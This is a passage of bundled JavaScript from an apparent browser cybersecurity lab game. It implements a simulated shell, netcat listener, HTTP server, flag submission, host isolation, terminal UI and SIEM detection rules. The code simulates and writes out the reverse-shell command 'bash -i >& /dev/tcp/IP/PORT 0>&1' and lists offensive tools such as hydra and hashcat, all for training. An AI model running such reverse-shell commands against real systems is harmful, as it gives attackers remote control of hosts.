    const { f: f2, _ } = opt(x.args, "p e w");
    if (f2.l) {
      const port = +(f2.p || _[0]);
      if (!port) throw E("usage: nc -lvnp PORT");
      if (port < 1024 && x.u.uid !== 0) throw E("nc: Permission denied (ports below 1024 need root)");
      const K2 = x.h.ips.map((i) => `${i}:${port}`);
      if (K2.some((k) => x.w.listeners.has(k))) throw E("nc: Address already in use");
      let got = null;
      const L2 = { accept: (g) => got = g };
      K2.forEach((k) => x.w.listeners.set(k, L2));
      x.out(`listening on [any] ${port} ...
`);
      x.w.emit("listen", { port });
      try {
        while (!got) await x.sleep(150);
      } finally {
        K2.forEach((k) => x.w.listeners.delete(k));
      }
      x.out(`connect to [${x.h.ips[0]}] from (UNKNOWN) [${got.src}] 40822
`);
      x.sh.push(got.h, got.user, { cwd: got.cwd, via: "nc", pid: got.pid });
      return 0;
    }
    const [t2, p] = _, ip = t2 && x.w.resolve(t2, x.h);
    if (!ip || !p) throw E("usage: nc [-zv] host port   or   nc -lvnp port");
    if (f2.e) return x.sh.reverse(t2, +p, x);
    const r = x.w.knock(x.h, ip, +p);
    if (r.state !== "open") {
      if (r.state !== "closed") await x.sleep(800);
      throw E(`${t2} [${ip}] ${p} : ${r.state === "closed" ? "Connection refused" : r.state === "filtered" ? "Connection timed out" : "No route to host"}`);
    }
    x.out(f2.z || f2.v ? `${t2} [${ip}] ${p} (${PORTN[p] || "?"}) open
` : "");
    if (!f2.z) x.out(r.svc.banner || (r.svc.name === "ssh" ? `SSH-2.0-OpenSSH_${r.svc.version} Debian
` : `${r.svc.product} ${r.svc.version}
`));
  });
  def("python3 python", async (x) => {
    if (x.args.join(" ").startsWith("-m http.server")) {
      const port = +(x.args[2] || 8e3);
      const K2 = x.h.ips.map((i) => `${i}:${port}`);
      const L2 = { http: (q) => x.out(`${q.from} - - [${hms(Date.now())}] "${q.method} ${q.path} HTTP/1.1" 200 -
`) };
      K2.forEach((k) => x.w.listeners.set(k, L2));
      x.out(`Serving HTTP on 0.0.0.0 port ${port} (http://0.0.0.0:${port}/) ...
`);
      x.w.emit("listen", { port, http: true });
      try {
        for (; ; ) await x.sleep(300);
      } finally {
        K2.forEach((k) => x.w.listeners.delete(k));
      }
    }
    const m2 = x.args.join(" ").match(/pty\.spawn/);
    if (m2) return 0;
    throw E('python3: only "python3 -m http.server PORT" is available in this lab');
  });
  def("submit", (x) => {
    const v = x.args[0];
    if (!v) throw E("usage: submit FLAG{...}");
    const r = { v, ok: false, msg: "That flag is not valid." };
    x.w.emit("flag", r);
    x.out((r.ok ? c.green : c.red)(r.msg) + "\n");
    return r.ok ? 0 : 1;
  }, { builtin: 1 });
  def("isolate", (x) => {
    x.root();
    const [n, off] = x.args, h2 = x.w.hosts[n];
    if (!h2) throw E(`usage: isolate HOST [off]. Hosts: ${Object.keys(x.w.hosts).join(", ")}`);
    h2.isolated = off !== "off";
    x.w.log(h2, "sys", `edr: host network isolation ${h2.isolated ? "ON" : "OFF"}`, { type: "isolate", sev: "low" });
    x.w.emit("fw", { host: n });
    x.w.emit("isolate", { host: n, on: h2.isolated });
    x.out(`${n}: network isolation ${h2.isolated ? c.yellow("ON") : c.green("OFF")}
`);
  });
  def("newip", async (x) => {
    x.out("Switching to another lab address...\n");
    await x.sleep(4e3);
    const last = +x.h.ips[0].split(".")[3];
    x.h.nics[0].addrs[0].ip = `10.10.14.${last > 225 ? 9 : last + rand(3, 20)}`;
    x.h.syncNics();
    x.out(`eth0 is now ${c.cyan(x.h.ips[0])}
`);
    x.w.emit("hosts");
  });
  def("neofetch fastfetch", (x) => {
    const art2 = ["                   -.", "                  .o+.", "                 `ooo/", "                `+oooo:", "               `+oooooo:", "               -+oooooo+:", "             `/:-:++oooo+:", "            `/++++/+++++++:", "           `/++++++++++++++:", "          `/+++ooooooooooooo/`", "         ./ooosssso++osssssso+`", "        .oossssso-````/ossssss+`", "       -osssssso.      :ssssssso.", "      :osssssss/        osssso+++.", "     /ossssssss/        +ssssooo/-", "   `/ossssso+/:-        -:/+osssso+-", "  `+sso+:-`                 `.-/+oso:", " `++:.                           `-/+/", " .`                                 `/"];
    const h2 = x.h, up = "1 hour, " + (12 + h2.name.length * 7 % 48) + " mins";
    const info = [
      `${c.accent(c.bold("root"))}@${c.accent(c.bold(h2.name))}`,
      c.accent("-----------------"),
      `${c.accent("OS")}: ${h2.os}`,
      `${c.accent("Kernel")}: 6.13.8-zen1-1-zen`,
      `${c.accent("Uptime")}: ${up}`,
      `${c.accent("Packages")}: 383 (pacman)`,
      `${c.accent("Shell")}: bash 5.2.37`,
      `${c.accent("WM")}: Breachpoint (tiling)`,
      `${c.accent("Theme")}: ${DESKTOP.theme}`,
      `${c.accent("Terminal")}: breach-term`,
      `${c.accent("CPU")}: AMD Ryzen 5 7500F (sim)`,
      `${c.accent("Memory")}: 333MiB / 3869MiB`,
      `${c.accent("Local IP")}: ${h2.ips[0]}`,
      "",
      `${c.accent("Scope")}: TAyriBox lab network only`,
      [c.dim, c.red, c.green, c.yellow, c.blue, c.magenta, c.cyan, c.bold].map((f2) => f2("\u2588\u2588\u2588")).join("")
    ];
    const n = Math.max(art2.length, info.length);
    for (let k = 0; k < n; k++) x.out(c.accent(pad(art2[k] || "", 38)) + "  " + (info[k] || "") + "\n");
  });
  var OFFENSIVE_BIN = ["nmap", "gobuster", "hydra", "john", "hashcat", "whois", "hashid", "newip"];
  var BASE_BIN = Object.keys(COMMANDS).filter((k) => !COMMANDS[k].builtin && ![...OFFENSIVE_BIN, "bash", "sh", "dash", "isolate"].includes(k));

  // src/engine/shell.js
  var ShErr = class extends Error {
    constructor(m2, code3 = 1) {
      super(m2);
      this.code = code3;
    }
  };
  function lex(line) {
    const toks = [];
    let i = 0, w = null;
    const push = () => {
      if (w) {
        toks.push({ w });
        w = null;
      }
    };
    const add2 = (t2, q) => {
      w ??= [];
      const l2 = w[w.length - 1];
      if (l2 && l2.q === q) l2.t += t2;
      else w.push({ t: t2, q });
    };
    while (i < line.length) {
      const ch = line[i];
      if (/\s/.test(ch)) {
        push();
        if (ch === "\n") toks.push({ op: ";" });
        i++;
        continue;
      }
      if (ch === "#" && !w) {
        while (i < line.length && line[i] !== "\n") i++;
        continue;
      }
      if (ch === "'") {
        const e = line.indexOf("'", i + 1);
        if (e < 0) throw new ShErr("unexpected EOF while looking for matching `''");
        add2(line.slice(i + 1, e), "s");
        i = e + 1;
        continue;
      }
      if (ch === '"') {
        let s2 = "";
        i++;
        while (i < line.length && line[i] !== '"') {
          if (line[i] === "\\" && /["\\$`]/.test(line[i + 1] || "")) {
            if (line[i + 1] === "$") {
              add2(s2, "d");
              s2 = "";
              add2("$", "s");
            } else s2 += line[i + 1];
            i += 2;
          } else s2 += line[i++];
        }
        if (i >= line.length) throw new ShErr("unexpected EOF while looking for matching `\"'");
        add2(s2, "d");
        i++;
        continue;
      }
      if (ch === "\\") {
        if (line[i + 1] === "\n") {
          i += 2;
          continue;
        }
        add2(line[i + 1] ?? "", "s");
        i += 2;
        continue;
      }
      if (ch === "$" && line[i + 1] === "(") {
        let d = 1, j = i + 2;
        while (j < line.length && d) {
          if (line[j] === "(") d++;
          if (line[j] === ")") d--;
          j++;
        }
        add2(line.slice(i, j), "");
        i = j;
        continue;
      }
      const m2 = line.slice(i).match(/^(2>&1|2>>|2>|>&2|>&|&>|>>|>|<|\|\||&&|\||;|&)/);
      if (m2 && !(m2[1][0] === "2" && w)) {
        push();
        toks.push({ op: m2[1] });
        i += m2[1].length;
        continue;
      }
      add2(ch, "");
      i++;
    }
    push();
    return toks;
  }
  function parse(line) {
    const list2 = [];
    let pipe = [], cmd = { words: [], redir: [] }, join = ";";
    const endCmd = () => {
      if (cmd.words.length || cmd.redir.length) pipe.push(cmd);
      cmd = { words: [], redir: [] };
    };
    const endPipe = (op) => {
      endCmd();
      if (pipe.length) list2.push({ pipe, join });
      else if (op !== ";") throw new ShErr(`syntax error near unexpected token \`${op}'`, 2);
      pipe = [];
      join = op === "&" ? ";" : op;
    };
    const T = lex(line);
    for (let i = 0; i < T.length; i++) {
      const t2 = T[i];
      if (t2.w) {
        cmd.words.push(t2.w);
        continue;
      }
      if (t2.op === "|") {
        endCmd();
        if (!pipe.length) throw new ShErr("syntax error near unexpected token `|'", 2);
      } else if (["&&", "||", ";", "&"].includes(t2.op)) endPipe(t2.op);
      else if (t2.op === "2>&1" || t2.op === ">&2") cmd.redir.push({ op: t2.op });
      else {
        const n = T[++i];
        if (!n?.w) throw new ShErr("syntax error near unexpected token `newline'", 2);
        cmd.redir.push({ op: t2.op, w: n.w });
      }
    }
    endPipe(";");
    return list2;
  }
  var Shell = class {
    constructor(world, host, user, o = {}) {
      this.w = world;
      this.quiet = o.quiet;
      this.frames = [];
      this.hist = [];
      this.last = 0;
      this.push(host, user, { cwd: o.cwd, env: o.env, via: o.via });
    }
    push(h2, user, o = {}) {
      const u = h2.users[user];
      const cwd = o.cwd || (h2.fs.get(u.home) ? u.home : "/");
      this.frames.push({ h: h2, u, env: { HOME: u.home, USER: user, SHELL: "/bin/bash", PATH: "/usr/local/bin:/usr/bin:/bin", ...o.env || {} }, ...o, cwd });
    }
    get f() {
      return this.frames[this.frames.length - 1];
    }
    get ps1() {
      const f2 = this.f;
      const d = f2.cwd === f2.u.home ? "~" : f2.cwd.startsWith(f2.u.home + "/") && f2.u.home !== "/" ? "~" + f2.cwd.slice(f2.u.home.length) : f2.cwd;
      return { user: f2.u.name, host: f2.h.name, dir: d, root: f2.u.uid === 0 };
    }
    path(p) {
      return norm(p, this.f.cwd, this.f.u.home);
    }
    checkAlive(out) {
      while (this.frames.length > 1 && this.f.pid && (!this.f.h.procs.some((p) => p.pid === this.f.pid) || this.f.h.isolated)) {
        const f2 = this.frames.pop();
        out(c.red(`Connection to ${f2.h.name} closed by remote host.
`));
        this.last = 255;
        return false;
      }
      return true;
    }
    async expand(words2, io) {
      const out = [];
      for (const parts of words2) {
        let s2 = "", glob = false, quoted = false, split = null;
        for (const p of parts) {
          let t2 = p.t;
          if (p.q) quoted = true;
          if (p.q !== "s") {
            if (!p.q && !s2 && (t2 === "~" || t2.startsWith("~/"))) t2 = this.f.u.home + t2.slice(1);
            for (let m2; m2 = t2.match(/\$\(([^()]*(?:\([^()]*\))?[^()]*)\)|`([^`]+)`/); ) {
              const r = await this.sub(m2[1] ?? m2[2], io);
              const v = r.replace(/\n+$/, "").replace(/\$/g, "");
              t2 = t2.slice(0, m2.index) + v + t2.slice(m2.index + m2[0].length);
              if (!p.q) split = true;
            }
            t2 = t2.replace(/\$(\?|\$|\w+|\{\w+\})/g, (_, n) => {
              n = n.replace(/[{}]/g, "");
              return n === "?" ? this.last : n === "$" ? 4242 : this.f.env[n] ?? "";
            }).replace(/\u0001/g, "$");
            if (!p.q && /[*?]/.test(t2)) glob = true;
          }
          s2 += t2;
        }
        if (split && !quoted) {
          out.push(...s2.split(/\s+/).filter(Boolean));
          continue;
        }
        if (glob) {
          const g = this.glob(s2);
          if (g.length) {
            out.push(...g);
            continue;
          }
        }
        if (s2 || quoted) out.push(s2);
      }
      return out;
    }
    async sub(cmd, io) {
      let o = "";
      await this.exec(cmd, { ...io, out: (s2) => o += s2, nested: true });
      return strip(o);
    }
    glob(pat) {
      const abs = this.path(pat), segs = abs.split("/").filter(Boolean);
      let cur = ["/"];
      for (const s2 of segs) {
        const re = new RegExp("^" + s2.replace(/[.+^${}()|[\]\\]/g, "\\$&").replace(/\*/g, ".*").replace(/\?/g, ".") + "$");
        cur = cur.flatMap((d) => /[*?]/.test(s2) ? this.f.h.fs.list(d).filter((n) => re.test(n) && (s2[0] === "." || n[0] !== ".")).map((n) => (d === "/" ? "" : d) + "/" + n) : this.f.h.fs.get((d === "/" ? "" : d) + "/" + s2) ? [(d === "/" ? "" : d) + "/" + s2] : []);
      }
      if (pat.startsWith("/")) return cur;
      const base = this.f.cwd === "/" ? "/" : this.f.cwd + "/";
      return cur.map((p) => p.startsWith(base) ? p.slice(base.length) : p);
    }
    async exec(line, io) {
      const top = !io.nested && !this.quiet;
      const at = this.f;
      let cap = "";
      const o = { ...io, out: (s2) => {
        s2 = String(s2);
        if (cap.length < 6e4) cap += s2;
        io.out(s2);
      } };
      try {
        if (!this.checkAlive(o.out)) return this.last;
        for (const { pipe, join } of parse(line)) {
          if (join === "&&" && this.last !== 0 || join === "||" && this.last === 0) continue;
          this.last = await this.pipe(pipe, 0, null, o);
        }
      } catch (e) {
        if (e.name === "AbortError") {
          o.out("^C\n");
          this.last = 130;
        } else if (e instanceof ShErr) {
          o.out(`bash: ${e.message}
`);
          this.last = e.code;
        } else {
          o.out(`bash: internal error: ${e.message}
`);
          console.error(e);
          this.last = 1;
        }
      }
      if (top && line.trim()) this.w.emit("cmd", { line: line.trim(), host: at.h.name, user: at.u.name, out: strip(cap), code: this.last, cwd: this.f.cwd, now: { host: this.f.h.name, user: this.f.u.name } });
      return this.last;
    }
    async pipe(cmds, i, stdin, io) {
      const cmd = cmds[i], last = i === cmds.length - 1;
      const words2 = await this.expand(cmd.words, io);
      let outTo = null, app = false, errNull = false, errOut = false;
      for (const r of cmd.redir) {
        if (r.op === "2>&1") {
          errOut = true;
          continue;
        }
        if (r.op === ">&2") continue;
        const [f2] = await this.expand([r.w], io);
        const rs = f2?.match(/^\/dev\/tcp\/([\w.-]+)\/(\d+)$/);
        if (rs && /^(ba|da)?sh$/.test(basename(words2[0] || ""))) return this.reverse(rs[1], +rs[2], io);
        if (r.op === "<") {
          const p = this.path(f2);
          this.need(p, "r", f2);
          stdin = this.f.h.fs.read(p);
        } else if (r.op.startsWith("2")) errNull = true;
        else {
          if (r.op === "&>" || r.op === ">&") errOut = true;
          outTo = f2;
          app = r.op === ">>";
        }
      }
      if (outTo && outTo !== "/dev/null") {
        const p = this.path(outTo);
        if (!this.f.h.fs.canCreate(this.f.u, p)) throw new ShErr(`${outTo}: ${this.f.h.fs.get(norm(p + "/..")) ? "Permission denied" : "No such file or directory"}`);
        if (this.f.h.fs.get(p)?.type === "d") throw new ShErr(`${outTo}: Is a directory`);
      }
      let buf = "", chain = Promise.resolve(), streamed = false;
      const live = !last && !outTo && !(/tcpdump|ping/.test(words2[0]) && words2.some((x) => /^-\w*[rc]$/.test(x))) && ["tail", "tcpdump", "ping", "journalctl"].includes(basename(words2[0] || "")) && words2.some((x) => /^-\w*f$/.test(x) || /tcpdump|ping/.test(x));
      const fhost = this.f.h;
      const out = (s2) => {
        s2 = String(s2);
        if (outTo) buf += strip(s2);
        else if (last) io.out(s2);
        else if (live) {
          streamed = true;
          chain = chain.then(() => this.pipe(cmds, i + 1, s2, io));
        } else buf += s2;
      };
      const err = (s2) => {
        if (errNull) return;
        if (errOut) out(s2);
        else io.out(s2);
      };
      let code3;
      try {
        code3 = await this.call(words2, { stdin, out, err, io, tty: last && !outTo });
      } finally {
        if (outTo && outTo !== "/dev/null") {
          const p = this.path(outTo);
          if (app && fhost.fs.get(p)) fhost.fs.append(p, buf);
          else fhost.fs.put(p, buf, fhost.fs.get(p) ? {} : { owner: this.f.u.name });
          this.w.emit("fs", { host: fhost.name, path: p });
          buf = "";
        }
      }
      await chain;
      return last || streamed ? code3 : this.pipe(cmds, i + 1, strip(buf), io);
    }
    need(p, m2, shown) {
      const fs = this.f.h.fs, n = fs.get(p);
      if (!n) {
        if (!fs.can(this.f.u, norm(p + "/.."), "x") && fs.get(norm(p + "/.."))) throw new ShErr(`${shown}: Permission denied`);
        throw new ShErr(`${shown}: No such file or directory`);
      }
      if (!fs.can(this.f.u, p, m2)) throw new ShErr(`${shown}: Permission denied`);
      return n;
    }
    /* run an already-expanded argv. asUser lets sudo and SUID programs change identity. */
    async call(words2, x, asUser) {
      if (!words2.length) return 0;
      let [name, ...args] = words2;
      const asg = name.match(/^(\w+)=(.*)$/s);
      if (asg) {
        this.f.env[asg[1]] = asg[2];
        return words2.length > 1 ? this.call(args, x, asUser) : 0;
      }
      const f2 = this.f, h2 = f2.h;
      let u = asUser || f2.u;
      const cmdName = basename(name);
      let def2 = COMMANDS[cmdName];
      if (!def2?.builtin) {
        let p = name.includes("/") ? this.path(name) : ["/usr/local/bin/", "/usr/bin/", "/bin/"].map((d) => d + name).find((q) => h2.fs.get(q));
        let node = p && h2.fs.get(p);
        if (node && p === "/usr/bin/bash") node = h2.fs.get("/bin/bash");
        if (!node) {
          x.err(name.includes("/") ? `bash: ${name}: No such file or directory
` : `bash: ${name}: command not found
`);
          return 127;
        }
        if (node.type === "d") {
          x.err(`bash: ${name}: Is a directory
`);
          return 126;
        }
        if (!h2.fs.can(u, p, "x")) {
          x.err(`bash: ${name}: Permission denied
`);
          return 126;
        }
        const bin = node.content.match(/^\x7fELF (\S+)/);
        if (!bin) return this.script(node.content, args, x, u);
        def2 = COMMANDS[bin[1]] || null;
        if (!def2) {
          x.out(`${cmdName}: (simulated program, no output)
`);
          return 0;
        }
        if (node.mode & 2048 && node.owner === "root") u = Object.assign(Object.create(u), { suid: h2.users.root });
      }
      const ctx = {
        ...x,
        sh: this,
        w: this.w,
        h: h2,
        fs: h2.fs,
        u,
        args,
        name: cmdName,
        signal: x.io.signal,
        tty: x.tty,
        sleep: (ms) => this.w.sleep(ms, x.io.signal),
        prompt: (t2, hidden) => x.io.prompt ? x.io.prompt(t2, hidden) : null,
        path: (p) => norm(p, f2.cwd, f2.u.home),
        read: (p) => {
          const q = norm(p, f2.cwd, f2.u.home), n = h2.fs.get(q);
          if (!n) throw new ShErr(`${cmdName}: ${p}: ${h2.fs.can(u, norm(q + "/.."), "x") || !h2.fs.get(norm(q + "/..")) ? "No such file or directory" : "Permission denied"}`);
          if (n.type === "d") throw new ShErr(`${cmdName}: ${p}: Is a directory`);
          if (!h2.fs.can(u, q, "r")) throw new ShErr(`${cmdName}: ${p}: Permission denied`);
          return n.content;
        },
        write: (p, s2, o) => {
          const q = norm(p, f2.cwd, f2.u.home);
          if (h2.fs.get(q)?.type === "d") throw new ShErr(`${cmdName}: ${p}: Is a directory`);
          if (!h2.fs.canCreate(u, q)) throw new ShErr(`${cmdName}: ${p}: ${h2.fs.get(norm(q + "/..")) ? "Permission denied" : "No such file or directory"}`);
          h2.fs.put(q, s2, h2.fs.get(q) ? {} : { owner: u.name, group: u.name, ...o });
          this.w.emit("fs", { host: h2.name, path: q });
        },
        root: () => {
          if (u.uid !== 0) throw new ShErr(`${cmdName}: Permission denied (you must be root; try sudo)`);
        },
        call: (a, as) => this.call(a, x, as || u),
        input: (files) => files.length ? files.map((p) => ctx.read(p)).join("") : x.stdin ?? ""
      };
      try {
        return await def2.run(ctx) || 0;
      } catch (e) {
        if (e instanceof ShErr) {
          x.err(e.message + "\n");
          return e.code;
        }
        throw e;
      }
    }
    async script(text, args, x, u) {
      const save2 = this.f.u;
      let code3 = 0;
      this.frames.push({ ...this.f, u, env: { ...this.f.env, ...Object.fromEntries(args.map((a, i) => [i + 1, a])) } });
      const depth = this.frames.length;
      try {
        for (const l2 of text.split("\n")) if (l2.trim() && !l2.startsWith("#")) {
          code3 = await this.exec(l2, { ...x.io, out: x.out, nested: true });
          if (this.frames.length !== depth) return code3;
        }
      } finally {
        if (this.frames.length === depth) this.frames.pop();
      }
      void save2;
      return code3;
    }
    async reverse(ip, port, io) {
      const dst = this.w.resolve(ip, this.f.h), l2 = this.w.listeners.get(`${dst}:${port}`);
      const srcIp = this.f.h.ips.find((i) => this.w.routable(i, dst));
      if (!l2 || l2.http || !srcIp) {
        io.out(`bash: connect: Connection refused
`);
        return 1;
      }
      this.w.pkt({ src: srcIp, dst, proto: "TCP", sport: 40822, dport: port, info: `40822 \u2192 ${port} [SYN]`, data: "" });
      const p = this.f.h.proc(this.f.u.name, `bash -i >& /dev/tcp/${ip}/${port} 0>&1`);
      this.f.h.conns.push({ pid: p.pid, local: `${srcIp}:40822`, peer: `${dst}:${port}`, prog: "bash" });
      this.w.log(this.f.h, "proc", `audit: EXECVE ppid=nginx uid=${this.f.u.uid} a0="bash" a1="-i" dest=${dst}:${port}`, { type: "revshell", sev: "high", user: this.f.u.name, ip: dst });
      l2.accept({ h: this.f.h, user: this.f.u.name, cwd: this.f.cwd, src: srcIp, pid: p.pid });
      this.w.emit("revshell", { host: this.f.h.name, user: this.f.u.name });
      return 0;
    }
    complete(line) {
      const m2 = line.match(/(\S*)$/), word = m2[1], first = !line.slice(0, m2.index).trim() || /[|;&]\s*$/.test(line.slice(0, m2.index)) || /\bsudo\s+$/.test(line.slice(0, m2.index));
      let opts2;
      if (first && !word.includes("/")) opts2 = [...Object.keys(COMMANDS).filter((k) => COMMANDS[k].builtin), ...this.f.h.fs.list("/usr/bin")].filter((k) => k.startsWith(word)).map((k) => k + " ");
      else {
        const k = word.lastIndexOf("/"), dir = k >= 0 ? word.slice(0, k + 1) : "", part = word.slice(k + 1), d = this.path(dir || ".");
        if (!this.f.h.fs.can(this.f.u, d, "r")) return { word, opts: [] };
        opts2 = this.f.h.fs.list(d).filter((n) => n.startsWith(part) && (part || n[0] !== ".")).map((n) => dir + n + (this.f.h.fs.get((d === "/" ? "" : d) + "/" + n)?.type === "d" ? "/" : " "));
      }
      return { word, opts: [...new Set(opts2)] };
    }
  };

  // src/ui/term.js
  var Terminal = class {
    constructor(session2, entry, { onEdit, banner } = {}) {
      this.session = session2;
      this.w = session2.w;
      this.onEdit = onEdit;
      this.sh = new Shell(this.w, this.w.hosts[entry.host], entry.user, {});
      this.hist = [];
      this.hi = 0;
      this.busy = false;
      this.abort = null;
      this.queue = [];
      this.pendingPrompt = null;
      this.autoAnswers = [];
      this.out = h("div", { class: "term-out" });
      this.input = h("input", { class: "term-in", spellcheck: "false", autocapitalize: "off", autocomplete: "off" });
      this.promptEl = h("span", { class: "prompt" });
      this.inrow = h("div", { class: "term-inrow" }, this.promptEl, this.input);
      this.root = h("div", { class: "term", tabindex: "0" }, this.out, this.inrow);
      this.io = {
        out: (s2) => this.write(s2),
        clear: () => {
          this.out.innerHTML = "";
        },
        edit: (ctx) => this.onEdit?.(ctx),
        prompt: (text, hidden) => new Promise((res) => {
          if (this.autoAnswers.length) {
            const v = this.autoAnswers.shift();
            this.write(`${text}${hidden ? "" : v}
`);
            return res(v);
          }
          this.pendingPrompt = { res, hidden };
          this.promptEl.innerHTML = `<span class="s">${text}</span>`;
          this.input.type = hidden ? "password" : "text";
          this.input.value = "";
          this.focus();
        }),
        get signal() {
          return void 0;
        }
      };
      this.root.addEventListener("mousedown", (e) => {
        if (!getSelection().toString() && e.target.tagName !== "INPUT") setTimeout(() => this.focus(), 0);
      });
      this.input.addEventListener("keydown", (e) => this.key(e));
      if (banner) this.write(banner);
      this.setPrompt();
    }
    focus() {
      this.input.focus();
    }
    write(s2) {
      const node = h("span", { class: "term-line", html: ansi(s2) });
      this.out.append(node);
      this.out.scrollTop = this.out.scrollHeight;
    }
    setPrompt() {
      if (this.pendingPrompt || this.busy) return;
      const p = this.sh.ps1;
      this.promptEl.innerHTML = `<span class="br">[ </span><span class="u">${p.user}</span><span class="at">@</span><span class="h">${p.host}</span><span class="d"> ${p.dir}</span><span class="br"> ]${p.root ? "#" : "$"}&nbsp;</span>`;
      this.input.type = "text";
    }
    async key(e) {
      if (this.pendingPrompt) {
        if (e.key === "Enter") {
          const { res, hidden } = this.pendingPrompt;
          this.pendingPrompt = null;
          this.promptEl.innerHTML = "";
          const v = this.input.value;
          this.write((hidden ? "" : v) + "\n");
          this.input.value = "";
          this.input.type = "text";
          res(v);
        } else if (e.key === "c" && e.ctrlKey) {
          const { res } = this.pendingPrompt;
          this.pendingPrompt = null;
          this.input.value = "";
          this.input.type = "text";
          this.write("^C\n");
          res(null);
        }
        return;
      }
      if (e.metaKey) return;
      if (e.key === "Enter") {
        e.preventDefault();
        const line = this.input.value;
        this.input.value = "";
        await this.submit(line);
      } else if (e.key === "Tab") {
        e.preventDefault();
        this.tab();
      } else if (e.key === "ArrowUp") {
        e.preventDefault();
        if (this.hi > 0) this.input.value = this.hist[--this.hi] || "";
      } else if (e.key === "ArrowDown") {
        e.preventDefault();
        if (this.hi < this.hist.length) this.input.value = this.hist[++this.hi] || "";
      } else if (e.key === "c" && e.ctrlKey) {
        if (this.busy && this.abort) {
          this.abort.abort();
        } else {
          this.write(this.rendered() + "^C\n");
          this.input.value = "";
        }
      } else if (e.key === "l" && e.ctrlKey) {
        e.preventDefault();
        this.out.innerHTML = "";
      }
    }
    rendered() {
      const p = this.sh.ps1;
      return `\x1B[95m[ \x1B[0m\x1B[95m${p.user}\x1B[0m@\x1B[32m${p.host}\x1B[0m\x1B[33m ${p.dir}\x1B[0m\x1B[95m ]${p.root ? "#" : "$"} \x1B[0m`;
    }
    tab() {
      const { word, opts: opts2 } = this.sh.complete(this.input.value);
      if (opts2.length === 1) this.input.value = this.input.value.slice(0, this.input.value.length - word.length) + opts2[0];
      else if (opts2.length > 1) {
        const common = opts2.reduce((a, b) => {
          let i = 0;
          while (i < a.length && a[i] === b[i]) i++;
          return a.slice(0, i);
        });
        if (common.length > word.length) this.input.value = this.input.value.slice(0, this.input.value.length - word.length) + common;
        this.write(this.rendered() + this.input.value + "\n" + opts2.map((o) => o.trim()).join("   ") + "\n");
      }
    }
    async submit(line) {
      if (this.busy) {
        this.queue.push(line);
        return;
      }
      this.write(this.rendered() + line + "\n");
      if (line.trim()) {
        this.hist.push(line);
        this.sh.hist.push(line);
      }
      this.hi = this.hist.length;
      this.busy = true;
      this.promptEl.innerHTML = "";
      this.abort = new AbortController();
      const io = { ...this.io, signal: this.abort.signal };
      try {
        await this.sh.exec(line, io);
      } catch (err) {
        this.write(`\x1B[31m${err.message}\x1B[0m
`);
      }
      this.busy = false;
      this.abort = null;
      this.setPrompt();
      if (this.queue.length) {
        const next = this.queue.shift();
        await this.submit(next);
      }
    }
    runCanned(line, answers) {
      if (answers) this.autoAnswers.push(...answers);
      this.input.value = "";
      return this.submit(line);
    }
    dispose() {
    }
  };

  // src/engine/siem.js
  function parseQuery(q) {
    const [left, right] = q.split("|").map((s2) => s2.trim());
    const terms = [];
    for (const m2 of (left || "").matchAll(/(-?)(?:(\w+):)?(?:"([^"]*)"|(\S+))/g)) terms.push({ not: !!m2[1], f: m2[2], v: (m2[3] ?? m2[4]).toLowerCase() });
    let agg = null;
    if (right) {
      const m2 = right.match(/^count(?:\s+by\s+(\w+))?\s*(?:(>=|>)\s*(\d+))?(?:\s+in\s+(\d+)\s*(s|m)?)?$/i);
      if (!m2) throw new Error("After | write for example: count by ip > 5 in 60s");
      agg = { by: m2[1]?.toLowerCase() || null, n: m2[3] ? +m2[3] + (m2[2] === ">=" ? 0 : 1) : 1, win: m2[4] ? +m2[4] * (m2[5] === "m" ? 60 : 1) * 1e3 : Infinity };
    }
    return { terms, agg };
  }
  var field = (e, f2) => {
    if (f2 === "src") f2 = "ip";
    if (f2 === "severity") f2 = "sev";
    return e[f2];
  };
  var match = (e, terms) => terms.every((t2) => {
    let ok2;
    if (t2.f && ["source", "src", "ip", "user", "host", "type", "sev", "severity", "status", "ua", "path", "method"].includes(t2.f)) {
      const v = String(field(e, t2.f) ?? "").toLowerCase();
      ok2 = t2.v.includes("*") ? new RegExp("^" + t2.v.replace(/[.+?^${}()|[\]\\]/g, "\\$&").replace(/\*/g, ".*") + "$").test(v) : v === t2.v;
    } else {
      const s2 = (t2.f ? t2.f + ":" : "") + t2.v;
      let m2 = e.msg.toLowerCase();
      ok2 = m2.includes(s2);
      if (!ok2 && m2.includes("%")) {
        try {
          ok2 = decodeURIComponent(m2.replace(/\+/g, " ")).includes(s2);
        } catch {
        }
      }
    }
    return ok2 !== t2.not;
  });
  function runQuery(q, events) {
    const { terms, agg } = parseQuery(q);
    const hits = events.filter((e) => match(e, terms));
    if (!agg) return { hits, groups: null, alerts: hits.length ? [{ key: "", events: hits }] : [] };
    const G = /* @__PURE__ */ new Map();
    for (const e of hits) {
      const k = agg.by ? String(field(e, agg.by) ?? "-") : "all";
      if (!G.has(k)) G.set(k, []);
      G.get(k).push(e);
    }
    const alerts = [];
    for (const [k, L2] of G) {
      for (let i = 0, j = 0; i < L2.length; i++) {
        while (L2[i].t - L2[j].t > agg.win) j++;
        if (i - j + 1 >= agg.n) {
          alerts.push({ key: k, events: L2.slice(j, i + 1) });
          break;
        }
      }
    }
    return { hits, groups: [...G].map(([k, v]) => [k, v.length]).sort((a, b) => b[1] - a[1]), alerts };
  }
  var Detector = class {
    constructor(w) {
      this.w = w;
      this.last = {};
      this.off = w.on((e) => {
        if (e.type === "log") this.check(e.ev);
      });
    }
    check(ev) {
      for (const r of this.w.rules) {
        if (!r.on) continue;
        let p;
        try {
          p = r.p ??= parseQuery(r.q);
        } catch {
          continue;
        }
        if (!match(ev, p.terms)) continue;
        const a = p.agg, key = a?.by ? String(field(ev, a.by) ?? "-") : ev.host;
        if (a && a.n > 1) {
          const since = a.win === Infinity ? 0 : Date.now() - a.win;
          let n = 0;
          for (let i = this.w.events.length - 1; i >= 0 && n < a.n; i--) {
            const e = this.w.events[i];
            if (e.t < since) break;
            if (match(e, p.terms) && (!a.by || String(field(e, a.by) ?? "-") === key)) n++;
          }
          if (n < a.n) continue;
        }
        const id = r.name + "|" + key;
        if (Date.now() - (this.last[id] || 0) < 45e3) continue;
        this.last[id] = Date.now();
        const al = { id: this.w.alerts.length + 1, t: Date.now(), rule: r.name, sev: r.sev || "med", ip: ev.ip, host: ev.host, user: ev.user, msg: ev.msg, tip: r.tip };
        this.w.alerts.push(al);
        this.w.emit("alert", { alert: al });
      }
    }
  };
  var STOCK_RULES = [
    { name: "Many failed SSH logins", q: "type:ssh_fail | count by ip > 5 in 60s", sev: "high", tip: "Someone is guessing passwords. Block the address, then remove the weakness they are guessing at." },
